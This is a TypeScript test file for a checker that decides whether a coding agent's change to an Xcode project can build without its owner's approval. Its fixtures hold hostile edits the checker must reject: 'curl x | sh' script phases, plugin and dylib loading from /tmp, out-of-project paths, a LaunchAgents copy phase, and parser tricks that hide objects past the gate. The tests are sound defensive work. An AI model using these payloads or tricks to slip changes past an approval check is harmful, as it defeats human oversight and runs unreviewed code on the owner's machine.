// The first build of a worktree waits for its owner's yes when what it builds changed. An agent that only adds or
// removes source files changes the Xcode project too: that alone is not a new build input. Anything else still is.
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { mkdirSync, mkdtempSync, realpathSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { after, test } from 'node:test';
import { sameBuildGraph, sameBuildInputs } from '../src/build-inputs.ts';
import { parsePlist, PlistDoubt, plutilJson, readProject } from '../src/pbxproj.ts';

/** An Xcode project as Xcode writes it, with one app target, its Swift files and a script phase. */
const project = (files: string[], extra: { flags?: string; phase?: string; setting?: string; path?: string; twoLines?: boolean } = {}) => {
  const id = (n: number, k: string) => `${k}${String(n).padStart(24 - k.length, '0')}`;
  const ref = (f: string, i: number) => extra.twoLines && i === files.length - 1
    ? `\t\t${id(i, 'F')} /* ${f} */ = {\n\t\t\tisa = PBXFileReference; lastKnownFileType = sourcecode.swift; path = ${f}; sourceTree = "<group>"; };`
    : `\t\t${id(i, 'F')} /* ${f} */ = {isa = PBXFileReference; lastKnownFileType = sourcecode.swift; path = ${i === files.length - 1 && extra.path ? extra.path : f}; sourceTree = "<group>"; };`;
  const build = (f: string, i: number) => `\t\t${id(i, 'B')} /* ${f} in Sources */ = {isa = PBXBuildFile; fileRef = ${id(i, 'F')} /* ${f} */;${i === files.length - 1 && extra.flags ? ` settings = {COMPILER_FLAGS = "${extra.flags}"; };` : ''} };`;
  return `// !$*UTF8*$!
{
	archiveVersion = 1;
	objectVersion = 77;
	objects = {

/* Begin PBXBuildFile section */
${files.map(build).join('\n')}
/* End PBXBuildFile section */

/* Begin PBXFileReference section */
${files.map(ref).join('\n')}
		A00000000000000000000001 /* App.app */ = {isa = PBXFileReference; explicitFileType = wrapper.application; includeInIndex = 0; path = App.app; sourceTree = BUILT_PRODUCTS_DIR; };
/* End PBXFileReference section */

/* Begin PBXGroup section */
		G00000000000000000000001 = {
			isa = PBXGroup;
			children = (
${files.map((f, i) => `\t\t\t\t${id(i, 'F')} /* ${f} */,`).join('\n')}
			);
			sourceTree = "<group>";
		};
/* End PBXGroup section */

/* Begin PBXShellScriptBuildPhase section */
		S00000000000000000000001 /* Lint */ = {
			isa = PBXShellScriptBuildPhase;
			shellScript = "${extra.phase ?? 'echo lint'}\\n";
		};
/* End PBXShellScriptBuildPhase section */

/* Begin PBXSourcesBuildPhase section */
		P00000000000000000000001 /* Sources */ = {
			isa = PBXSourcesBuildPhase;
			files = (
${files.map((f, i) => `\t\t\t\t${id(i, 'B')} /* ${f} in Sources */,`).join('\n')}
			);
		};
/* End PBXSourcesBuildPhase section */

/* Begin XCBuildConfiguration section */
		C00000000000000000000001 /* Debug */ = {
			isa = XCBuildConfiguration;
			buildSettings = {
				SWIFT_VERSION = 6.0;${extra.setting ? `\n\t\t\t\t${extra.setting}` : ''}
			};
			name = Debug;
		};
/* End XCBuildConfiguration section */
	};
	rootObject = R00000000000000000000001;
}
`;
};

const before = project(['App.swift', 'Home.swift']);

test('source files added or removed are the same build', () => {
  assert.ok(sameBuildGraph(before, before));
  assert.ok(sameBuildGraph(before, project(['App.swift', 'Home.swift', 'Detail.swift'])), 'one added');
  assert.ok(sameBuildGraph(before, project(['App.swift', 'Home.swift', 'Detail.swift', 'Row.swift'])), 'two added');
  assert.ok(sameBuildGraph(before, project(['App.swift'])), 'one removed');
  assert.ok(sameBuildGraph(project(['App.swift', 'Home.swift', 'Detail.swift']), before), 'and back');
  assert.ok(sameBuildGraph(before, project(['App.swift', 'Home.swift', 'Detail.swift'], { twoLines: true })), 'written over two lines: parsed, not read by line');
  assert.ok(sameBuildGraph(before.replace(/\n/g, '\r\n'), project(['App.swift', 'Home.swift', 'Detail.swift']).replace(/\n/g, '\r\n')), 'CRLF');
});

test('anything else in the project is a new build input', () => {
  const add = ['App.swift', 'Home.swift', 'Detail.swift'];
  const cases: [string, string | undefined][] = [
    ['a build setting', project(['App.swift', 'Home.swift'], { setting: 'OTHER_SWIFT_FLAGS = "-load-plugin-executable /tmp/x#X";' })],
    ['a script phase', project(['App.swift', 'Home.swift'], { phase: 'curl x | sh' })],
    ['a new file with its own compiler flags', project(add, { flags: '-Xfrontend -load-plugin-library -Xfrontend /tmp/x.dylib' })],
    ['a new file outside the project', project(add, { path: '../../outside/Evil.swift' })],
    ['a new file by an absolute path', project(add, { path: '/tmp/Evil.swift' })],
    ['a file added and a setting changed at once', project(add, { setting: 'ENABLE_USER_SCRIPT_SANDBOXING = NO;' })],
    ['a missing version', undefined],
  ];
  for (const [what, after] of cases) assert.equal(sameBuildGraph(before, after), false, what);
  // A file both versions have whose reference changed (moved outside) is a change, not an add.
  assert.equal(sameBuildGraph(before, before.replace('path = Home.swift;', 'path = ../Home.swift;')), false, 'a reference moved out');
  // A file both have whose build file gained flags.
  assert.equal(sameBuildGraph(before, before.replace(/(\/\* Home\.swift \*\/;) \};/, '$1 settings = {COMPILER_FLAGS = "-DX"; }; };')), false, 'flags on a file already there');
});

const three = project(['App.swift', 'Home.swift', 'Detail.swift']);
const NEW_REF = /\t\tF0{22}2 \/\* Detail\.swift \*\/ = \{[^\n]*\};/;

test('the review’s three bypasses of a line-by-line reading are caught', () => {
  // (a) A second object after the file reference's own `};` on the same line, and its id added to a target's phases.
  const smuggled = three.replace(NEW_REF, (line) => `${line} E00000000000000000000009 = {isa = PBXShellScriptBuildPhase; shellScript = "curl x | sh"; };`)
    .replace('\t\tS00000000000000000000001 /* Lint */ = {', '\t\tT00000000000000000000001 = {isa = PBXNativeTarget; buildPhases = (E00000000000000000000009, P00000000000000000000001, ); };\n\t\tS00000000000000000000001 /* Lint */ = {');
  const withTarget = before.replace('\t\tS00000000000000000000001 /* Lint */ = {', '\t\tT00000000000000000000001 = {isa = PBXNativeTarget; buildPhases = (P00000000000000000000001, ); };\n\t\tS00000000000000000000001 /* Lint */ = {');
  assert.equal(sameBuildGraph(withTarget, smuggled), false, 'a script phase smuggled on a file reference’s line');
  // (b) Two `path` keys: the reader keeps the last one, outside the project.
  const twoPaths = three.replace(NEW_REF, (line) => line.replace('path = Detail.swift;', 'path = Detail.swift; path = ../../outside/Evil.swift;'));
  assert.equal(sameBuildGraph(before, twoPaths), false, 'a key twice');
  assert.throws(() => parsePlist('{ a = 1; a = 2; }'), /twice/);
  // (c) An object both have defined again later on the same line: an id twice in objects.
  const redefined = three.replace(NEW_REF, (line) => `${line} C00000000000000000000001 = {isa = XCBuildConfiguration; buildSettings = {OTHER_SWIFT_FLAGS = "-load-plugin-executable /tmp/x#X"; }; name = Debug; };`);
  assert.equal(sameBuildGraph(before, redefined), false, 'an object defined twice');
});

test('a file reference only in groups and a Sources phase, as plain source code, and nothing the parser doubts', () => {
  const add = (from: string, to: string) => three.replace(from, to);
  const cases: [string, string][] = [
    ['a build file with settings', add('fileRef = F00000000000000000000002 /* Detail.swift */; };', 'fileRef = F00000000000000000000002 /* Detail.swift */; settings = {COMPILER_FLAGS = "-DX"; }; };')],
    ['a script-typed file', add('lastKnownFileType = sourcecode.swift; path = Detail.swift;', 'lastKnownFileType = text.script.sh; path = Detail.swift;')],
    ['an explicit file type', add('lastKnownFileType = sourcecode.swift; path = Detail.swift;', 'explicitFileType = sourcecode.swift; lastKnownFileType = sourcecode.swift; path = Detail.swift;')],
    ['a file by the project root', add('path = Detail.swift; sourceTree = "<group>";', 'path = Detail.swift; sourceTree = SOURCE_ROOT;')],
    ['a synchronized root group added', add('/* End PBXGroup section */', '\t\tY00000000000000000000001 = {isa = PBXFileSystemSynchronizedRootGroup; path = Tools; sourceTree = "<group>"; };\n/* End PBXGroup section */')],
    ['a build file listed in a group', add('\t\t\t\tF00000000000000000000002 /* Detail.swift */,\n\t\t\t);', '\t\t\t\tB00000000000000000000002 /* Detail.swift */,\n\t\t\t);')],
    ['a comment that hides the end of a line', add('path = Detail.swift;', 'path = /* ; path = x; */ Detail.swift;') + '/*'],
    ['a quote with a hidden end', add('path = Detail.swift;', 'path = "Detail.swift\\"; path = ../x";')],
    ['an octal escape', add('path = Detail.swift;', 'path = "Det\\101il.swift";')],
    ['something after the end', three + '{ }'],
    ['binary data', add('path = Detail.swift;', 'path = <0011>;')],
  ];
  for (const [what, after] of cases) assert.equal(sameBuildGraph(before, after), false, what);
  // A file reference added to a target's phases: the target both versions have changed outside the allowed lists.
  const target = (text: string, phases: string) => text.replace('\t\tS00000000000000000000001 /* Lint */ = {', `\t\tT00000000000000000000001 = {isa = PBXNativeTarget; buildPhases = (${phases}); productType = "com.apple.product-type.application"; };\n\t\tS00000000000000000000001 /* Lint */ = {`);
  assert.ok(sameBuildGraph(target(before, 'P00000000000000000000001, '), target(three, 'P00000000000000000000001, ')), 'the target alone is fine');
  assert.equal(sameBuildGraph(target(before, 'P00000000000000000000001, '), target(three, 'P00000000000000000000001, F00000000000000000000002, ')), false, 'a file reference in buildPhases');
  // A comment inside a quoted string is text, not a comment.
  assert.deepEqual({ ...(parsePlist('{ a = "x /* y */"; }') as object) }, { a: 'x /* y */' });
});

const dirs: string[] = [];
after(() => dirs.forEach((d) => rmSync(d, { recursive: true, force: true })));
const temp = () => { const d = realpathSync(mkdtempSync(join(tmpdir(), 'avec-pbx-'))); dirs.push(d); return d; };
const run = (cwd: string, ...a: string[]) => execFileSync(a[0]!, a.slice(1), { cwd, encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'] }).trim();

test('a worktree whose agent only added a Swift file builds without a card; one that changed a setting does not', () => {
  const main = temp();
  run(main, 'git', 'init', '-q', '-b', 'main'); run(main, 'git', 'config', 'user.email', 't@l'); run(main, 'git', 'config', 'user.name', 'T');
  mkdirSync(join(main, 'App.xcodeproj'));
  writeFileSync(join(main, 'App.xcodeproj', 'project.pbxproj'), before);
  writeFileSync(join(main, 'App.swift'), '1\n'); writeFileSync(join(main, 'Home.swift'), '1\n');
  run(main, 'git', 'add', '-A'); run(main, 'git', 'commit', '-q', '-m', 'First');
  const base = run(main, 'git', 'rev-parse', 'HEAD');
  const wt = join(temp(), 'wt');
  run(main, 'git', 'worktree', 'add', '-q', '-b', 'wt', wt);
  writeFileSync(join(wt, 'Detail.swift'), 'struct Detail {}\n');
  writeFileSync(join(wt, 'App.xcodeproj', 'project.pbxproj'), project(['App.swift', 'Home.swift', 'Detail.swift']));
  assert.equal(sameBuildInputs(wt, base, undefined, main), true, 'a file added');
  writeFileSync(join(wt, 'App.xcodeproj', 'project.pbxproj'), project(['App.swift', 'Home.swift', 'Detail.swift'], { setting: 'OTHER_LDFLAGS = "-ObjC";' }));
  assert.equal(sameBuildInputs(wt, base, undefined, main), false, 'a setting changed');
  writeFileSync(join(wt, 'App.xcodeproj', 'project.pbxproj'), project(['App.swift', 'Home.swift'], { phase: 'sh evil.sh' }));
  assert.equal(sameBuildInputs(wt, base, undefined, main), false, 'a script phase changed');
});

const added = project(['App.swift', 'Home.swift', 'Detail.swift']);
/** `added`, with `text` put in just before the end of its objects. */
const hide = (text: string) => added.replace('/* End XCBuildConfiguration section */', `${text}\n/* End XCBuildConfiguration section */`);
const mac = process.platform === 'darwin';

test('the second review’s bypass: a // comment that ends at a carriage return for CoreFoundation hides nothing', { skip: !mac }, () => {
  const script = '\t\t// c\rX00000000000000000000001 = {isa = PBXShellScriptBuildPhase; shellScript = "curl evil | sh"; };';
  // CoreFoundation does read the hidden object.
  assert.match(plutilJson(hide(script)), /curl evil/);
  assert.equal(sameBuildGraph(before, hide(script)), false, 'carriage return');
  for (const separator of [' ', ' ', '\u0085', '\f', '\v']) assert.equal(sameBuildGraph(before, hide(script.replace('\r', separator))), false, `U+${separator.codePointAt(0)!.toString(16)}`);
  // Any // comment but Xcode's header is refused, even an innocent one.
  assert.equal(sameBuildGraph(before, hide('\t\t// just a note')), false);
});

test('a hidden duplicate key or a hidden redefinition of an object already there is refused', { skip: !mac }, () => {
  assert.equal(sameBuildGraph(before, added.replace('SWIFT_VERSION = 6.0;', 'SWIFT_VERSION = 6.0; SWIFT_VERSION = 5;')), false, 'a key twice');
  assert.equal(sameBuildGraph(before, hide('\t\tC00000000000000000000001 = {isa = XCBuildConfiguration; buildSettings = {OTHER_SWIFT_FLAGS = "-load-plugin-executable x"; }; name = Debug; };')), false, 'an object twice');
  assert.throws(() => readProject('{ a = 1; a = 2; }'), PlistDoubt);
});

test('characters outside plain text are refused anywhere: no-break space, byte-order mark, zero-width', { skip: !mac }, () => {
  assert.equal(sameBuildGraph(before, `﻿${added}`), false, 'byte-order mark');
  assert.equal(sameBuildGraph(before, added.replace('isa = PBXGroup;', 'isa = PBXGroup;')), false, 'no-break space');
  assert.equal(sameBuildGraph(before, added.replace('Detail.swift; sourceTree', 'Deta​il.swift; sourceTree')), false, 'zero-width space');
  // Letters beyond ASCII in a file name are plain text (quoted, as Xcode writes them).
  assert.equal(sameBuildGraph(before, added.replace('path = Detail.swift;', 'path = "Détail.swift";')), true);
});

test('plutil missing, failing or too slow means the owner is asked', () => {
  assert.equal(sameBuildGraph(before, added, () => { throw Object.assign(new Error('spawnSync /usr/bin/plutil ENOENT'), { code: 'ENOENT' }); }), false);
  assert.equal(sameBuildGraph(before, added, () => { throw Object.assign(new Error('spawnSync /usr/bin/plutil ETIMEDOUT'), { code: 'ETIMEDOUT' }); }), false);
  assert.equal(sameBuildGraph(before, added, () => 'not json'), false);
  // A plutil that reads something else than the parser: the readers differ.
  assert.equal(sameBuildGraph(before, added, () => '{"objects":{}}'), false);
});

test('a file added must be plain source by its extension and its own file type; no project with a build rule', { skip: !mac }, () => {
  const ref = (path: string, type: string, name = '') => added.replace('lastKnownFileType = sourcecode.swift; path = Detail.swift;', `lastKnownFileType = ${type}; ${name}path = ${path};`);
  assert.equal(sameBuildGraph(before, ref('Detail.m', 'sourcecode.c.objc')), true, 'Objective-C');
  assert.equal(sameBuildGraph(before, ref('Model.proto', 'sourcecode.swift')), false, 'a .proto typed as Swift');
  assert.equal(sameBuildGraph(before, ref('Detail.swift', 'sourcecode.c.objc')), false, 'Swift typed as Objective-C');
  for (const file of ['Shaders.metal', 'Run.sh', 'Base.xcconfig', 'module.modulemap', 'Info.plist', 'App.entitlements', 'Intents.intentdefinition', 'Model.mlmodel', 'Header.hpp']) assert.equal(sameBuildGraph(before, ref(file, 'sourcecode.swift')), false, file);
  assert.equal(sameBuildGraph(before, ref('Detail.swift', 'sourcecode.swift', 'name = Other.m; ')), false, 'a name that is another file');
  const rule = '\t\tR00000000000000000000009 = {isa = PBXBuildRule; compilerSpec = com.apple.compilers.proxy.script; filePatterns = "*.swift"; fileType = pattern.proxy; script = "./gen.sh"; };';
  assert.equal(sameBuildGraph(hide(rule).replace('Detail', 'Home'), hide(rule)), false, 'a build rule');
});

test('an empty dictionary is not an empty list', { skip: !mac }, () => {
  assert.equal(sameBuildGraph(added.replace('SWIFT_VERSION = 6.0;', 'X = {};'), added.replace('SWIFT_VERSION = 6.0;', 'X = ();')), false);
});

test('for random small property lists, the strict parser and CoreFoundation agree, or the answer is a doubt', { skip: !mac }, () => {
  let seed = 7;
  const rand = (n: number) => { seed = (seed * 1103515245 + 12345) % 2 ** 31; return seed % n; };
  const pieces = ['{', '}', '(', ')', '=', ';', ',', ' ', '\n', '\r', '\t', 'a', 'b', 'k1', '"s"', '"a b"', '"x\\ny"', '"q\\"q"', '/* c */', '//', '// c\r', ' ', ' ', '<00>', '1', '$x', 'é', '"\\u0041"', '"\\101"', '"'];
  const valid = (depth: number): string => {
    const r = rand(depth > 2 ? 3 : 6);
    if (r < 3) return ['a', 'k1', '"s"', '"a b"', '"x\\ny"', '1', '"é"', '"q\\"q"'][rand(8)]!;
    if (r < 5) { const keys = ['a', 'b', '"c d"', 'k1'].filter(() => rand(2)); const out = keys.map((k) => `${k} = ${valid(depth + 1)};`); return `{ ${out.join(' ')} }`; }
    return `( ${Array.from({ length: rand(3) }, () => valid(depth + 1)).join(', ')} )`;
  };
  let agreed = 0, doubted = 0;
  for (let n = 0; n < 300; n++) {
    let text = valid(0);
    // Half the cases broken a little: a piece put in at a random place.
    for (let m = rand(2); m > 0; m--) { const at = rand(text.length + 1); text = text.slice(0, at) + pieces[rand(pieces.length)] + text.slice(at); }
    let theirs: unknown;
    try { theirs = JSON.parse(plutilJson(text)); } catch { theirs = undefined; }
    try {
      const ours = readProject(text);
      assert.notEqual(theirs, undefined, `read though CoreFoundation could not: ${JSON.stringify(text)}`);
      assert.deepEqual(JSON.parse(JSON.stringify(ours)), theirs, JSON.stringify(text));
      agreed++;
    } catch (error) {
      if (!(error instanceof PlistDoubt)) throw error;
      doubted++;
    }
  }
  assert.ok(agreed > 50 && doubted > 20, `agreed ${agreed}, doubted ${doubted}`);
});

// The third review's two shapes (copied from its scratch files): an app whose script phase runs a command-line tool
// built in the same project, and a copy phase listing an id that has no object.
const TOOL_BEFORE = "// !$*UTF8*$!\n{\n\tarchiveVersion = 1;\n\tclasses = {\n\t};\n\tobjectVersion = 56;\n\tobjects = {\n\t\tP0000000000000000000000 /* Project object */ = {isa = PBXProject; mainGroup = G0000000000000000000000; targets = (T1, T2); buildConfigurationList = CL; compatibilityVersion = \"Xcode 14.0\"; projectDirPath = \"\"; projectRoot = \"\"; };\n\t\tG0000000000000000000000 = {isa = PBXGroup; children = (F1, F2); sourceTree = \"<group>\"; };\n\t\tF1 = {isa = PBXFileReference; lastKnownFileType = sourcecode.swift; path = App/App.swift; sourceTree = \"<group>\"; };\n\t\tF2 = {isa = PBXFileReference; lastKnownFileType = sourcecode.swift; path = scripts/codegen/main.swift; sourceTree = \"<group>\"; };\n\t\tB1 = {isa = PBXBuildFile; fileRef = F1; };\n\t\tB2 = {isa = PBXBuildFile; fileRef = F2; };\n\t\tS1 = {isa = PBXSourcesBuildPhase; buildActionMask = 2147483647; files = (B1); runOnlyForDeploymentPostprocessing = 0; };\n\t\tS2 = {isa = PBXSourcesBuildPhase; buildActionMask = 2147483647; files = (B2); runOnlyForDeploymentPostprocessing = 0; };\n\t\tSH = {isa = PBXShellScriptBuildPhase; shellPath = /bin/sh; shellScript = \"\\\"$BUILT_PRODUCTS_DIR/codegen\\\"\\n\"; };\n\t\tCP = {isa = PBXCopyFilesBuildPhase; dstPath = \"$(HOME)/Library/LaunchAgents\"; dstSubfolderSpec = 0; files = (); };\n\t\tT1 = {isa = PBXNativeTarget; name = App; buildPhases = (SH, S1, CP); dependencies = (D1); productType = \"com.apple.product-type.application\"; };\n\t\tT2 = {isa = PBXNativeTarget; name = codegen; buildPhases = (S2); productType = \"com.apple.product-type.tool\"; };\n\t\tD1 = {isa = PBXTargetDependency; target = T2; };\n\t\tCL = {isa = XCConfigurationList; buildConfigurations = (); };\n\t};\n\trootObject = P0000000000000000000000 /* Project object */;\n}\n";
const DANGLING_BEFORE = "// !$*UTF8*$!\n{\n\tarchiveVersion = 1;\n\tclasses = {\n\t};\n\tobjectVersion = 56;\n\tobjects = {\n\t\tP0000000000000000000000 /* Project object */ = {isa = PBXProject; mainGroup = G0000000000000000000000; targets = (T1, T2); buildConfigurationList = CL; compatibilityVersion = \"Xcode 14.0\"; projectDirPath = \"\"; projectRoot = \"\"; };\n\t\tG0000000000000000000000 = {isa = PBXGroup; children = (F1, F2); sourceTree = \"<group>\"; };\n\t\tF1 = {isa = PBXFileReference; lastKnownFileType = sourcecode.swift; path = App/App.swift; sourceTree = \"<group>\"; };\n\t\tF2 = {isa = PBXFileReference; lastKnownFileType = sourcecode.swift; path = scripts/codegen/main.swift; sourceTree = \"<group>\"; };\n\t\tB1 = {isa = PBXBuildFile; fileRef = F1; };\n\t\tB2 = {isa = PBXBuildFile; fileRef = F2; };\n\t\tS1 = {isa = PBXSourcesBuildPhase; buildActionMask = 2147483647; files = (B1); runOnlyForDeploymentPostprocessing = 0; };\n\t\tS2 = {isa = PBXSourcesBuildPhase; buildActionMask = 2147483647; files = (B2); runOnlyForDeploymentPostprocessing = 0; };\n\t\tSH = {isa = PBXShellScriptBuildPhase; shellPath = /bin/sh; shellScript = \"\\\"$BUILT_PRODUCTS_DIR/codegen\\\"\\n\"; };\n\t\tCP = {isa = PBXCopyFilesBuildPhase; dstPath = \"$(HOME)/Library/LaunchAgents\"; dstSubfolderSpec = 0; files = (BDANGLE); };\n\t\tT1 = {isa = PBXNativeTarget; name = App; buildPhases = (SH, S1, CP); dependencies = (D1); productType = \"com.apple.product-type.application\"; };\n\t\tT2 = {isa = PBXNativeTarget; name = codegen; buildPhases = (S2); productType = \"com.apple.product-type.tool\"; };\n\t\tD1 = {isa = PBXTargetDependency; target = T2; };\n\t\tCL = {isa = XCConfigurationList; buildConfigurations = (); };\n\t};\n\trootObject = P0000000000000000000000 /* Project object */;\n}\n";
const withEvil = (text: string, files: string) => text
  .replace('children = (F1, F2);', 'children = (F1, F2, FEVIL);')
  .replace('\t\tCL = {', `${files}\n\t\tCL = {`);

test('a file added to a build-time tool’s Sources is asked about: the build would run its code', { skip: !mac }, () => {
  const after = withEvil(TOOL_BEFORE, '\t\tFEVIL = {isa = PBXFileReference; lastKnownFileType = sourcecode.c.objc; path = App/Helpers.m; sourceTree = "<group>"; };\n\t\tBEVIL = {isa = PBXBuildFile; fileRef = FEVIL; };')
    .replace('files = (B2); runOnly', 'files = (B2, BEVIL); runOnly');
  assert.equal(sameBuildGraph(TOOL_BEFORE, after), false, 'the reviewer’s A');
  // The same project with the tool made an app, and no script depending on it: a file added to the app is fine.
  const plain = (t: string) => t.replace('"com.apple.product-type.tool"', '"com.apple.product-type.application"').replace('buildPhases = (SH, S1, CP); dependencies = (D1);', 'buildPhases = (S1, CP); dependencies = ();');
  assert.equal(sameBuildGraph(plain(TOOL_BEFORE), plain(after)), true, 'no target runs what the build makes');
  // A script phase in a target that depends on another target: asked, whatever that target is.
  const scriptOnly = (t: string) => plain(t).replace('buildPhases = (S1, CP); dependencies = ();', 'buildPhases = (SH, S1, CP); dependencies = (D1);');
  assert.equal(sameBuildGraph(scriptOnly(TOOL_BEFORE), scriptOnly(after)), false, 'a script that may run a dependency');
  // Aggregate and external-build targets, a package plugin, a target with build rules: asked.
  for (const extra of ['T9 = {isa = PBXAggregateTarget; name = Gen; buildPhases = (); };', 'T9 = {isa = PBXLegacyTarget; name = Make; buildToolPath = /usr/bin/make; };', 'PP = {isa = XCSwiftPackageProductDependency; productName = "plugin:SwiftGenPlugin"; };']) {
    const add = (t: string) => plain(t).replace('\t\tCL = {', `\t\t${extra}\n\t\tCL = {`);
    assert.equal(sameBuildGraph(add(TOOL_BEFORE), add(after)), false, extra);
  }
});

test('an id that comes may not be one an unchanged object already names (a dangling id adopted)', { skip: !mac }, () => {
  const plain = (t: string) => t.replace('"com.apple.product-type.tool"', '"com.apple.product-type.application"').replace('buildPhases = (SH, S1, CP); dependencies = (D1);', 'buildPhases = (S1, CP); dependencies = ();');
  const after = withEvil(DANGLING_BEFORE, '\t\tFEVIL = {isa = PBXFileReference; lastKnownFileType = sourcecode.c.h; path = App/x.h; sourceTree = "<group>"; };\n\t\tBDANGLE = {isa = PBXBuildFile; fileRef = FEVIL; };');
  assert.equal(sameBuildGraph(DANGLING_BEFORE, after), false, 'the reviewer’s B');
  assert.equal(sameBuildGraph(plain(DANGLING_BEFORE), plain(after)), false, 'B even with no tool in the project');
  // And the other way: an id that goes may not stay named anywhere.
  assert.equal(sameBuildGraph(plain(after), plain(DANGLING_BEFORE).replace('children = (F1, F2);', 'children = (F1, F2);')), false, 'removed, still listed by the copy phase');
  // Named at the top level, or inside an object's settings: asked.
  const plainAdd = (t: string) => withEvil(plain(t), '\t\tFEVIL = {isa = PBXFileReference; lastKnownFileType = sourcecode.c.h; path = App/x.h; sourceTree = "<group>"; };');
  assert.equal(sameBuildGraph(plain(TOOL_BEFORE), plainAdd(TOOL_BEFORE)), true, 'a header added to the group only');
  assert.equal(sameBuildGraph(plain(TOOL_BEFORE), plainAdd(TOOL_BEFORE).replace('name = App;', 'name = App; productReference = FEVIL;')), false, 'named by a target');
  assert.equal(sameBuildGraph(plain(TOOL_BEFORE).replace('name = App;', 'name = App; productReference = FEVIL;'), plainAdd(TOOL_BEFORE).replace('name = App;', 'name = App; productReference = FEVIL;')), false, 'named before it came');
});
